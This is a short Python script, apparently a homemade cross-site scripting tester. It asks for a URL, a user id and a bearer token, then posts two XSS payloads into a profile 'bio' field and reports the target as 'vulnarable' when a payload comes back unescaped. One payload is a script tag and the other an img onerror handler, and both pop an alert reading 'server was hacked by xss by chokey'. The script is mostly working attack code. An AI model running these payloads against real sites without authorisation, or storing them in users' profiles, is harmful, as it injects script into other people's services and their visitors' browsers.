


import requests


base_url = input("enter a url with endpoint :: ")

user_id = input("inter a user id :: ")

token = input("inter a token :: ")

def xss():
 
       
       payload = [
               "<script>alert('server was hacked by xss by chokey')</script>",
               "<img src=x onerror=\"alert('server was hacked by xss by chokey')\">"

          
              ]
       header = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
       for pay in  payload:
                 
                 res = requests.post(f"{base_url}",
                       headers=header,json={"bio":pay})
       
                 if pay in res.text:
                        print("vulnarable..",pay)
                        print(res)
                 else:
                     print("sanitaize...",pay)



xss()

